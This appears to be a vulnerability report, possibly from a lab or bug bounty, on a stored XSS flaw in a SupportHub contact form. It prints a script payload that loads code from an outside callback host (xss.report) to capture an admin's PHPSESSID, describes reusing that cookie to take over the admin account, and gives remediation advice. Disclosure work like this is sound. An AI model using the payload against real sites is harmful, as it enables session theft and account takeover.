## Title
Stored XSS in SupportHub Contact Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Contact Support form at `https://supporthub.pwnedbox.site/`. User input submitted to the `Name, Subject, and Message` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://supporthub.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```
## POC / Steps to Reproduce
1. Interact with the interface at `https://supporthub.pwnedbox.site/` and submit the payloads at the `Contact Support` form as seen below.
    <img width="960" height="540" alt="SCR-20261130-qqve" src="https://github.com/user-attachments/assets/9242f2e5-a7e9-4ae4-a694-f59f5caae195" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in three input boxes - `Name`, `Subject` and `Message`.
    <img width="960" height="540" alt="SCR-20261130-qrbe" src="https://github.com/user-attachments/assets/92ba5ce1-b8ab-4d47-a947-1f7bc44513e3" />
    <img width="960" height="540" alt="SCR-20261130-qrcf" src="https://github.com/user-attachments/assets/20084a4f-cae3-4130-a73c-58156d4ba13d" />
    <img width="960" height="540" alt="SCR-20261130-qrea" src="https://github.com/user-attachments/assets/63bb8245-e925-4212-99a8-8dce563be4fe" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="960" height="540" alt="SCR-20261130-qric" src="https://github.com/user-attachments/assets/f1fb24bb-23a9-49a0-806c-61544028325b" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="960" height="540" alt="SCR-20261130-qrsb" src="https://github.com/user-attachments/assets/73f99f80-4375-4f08-abe9-d13921f29b73" />
    <img width="960" height="540" alt="SCR-20261130-qrxx" src="https://github.com/user-attachments/assets/cee433b1-2208-4b17-8a3f-9eb729ee979b" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
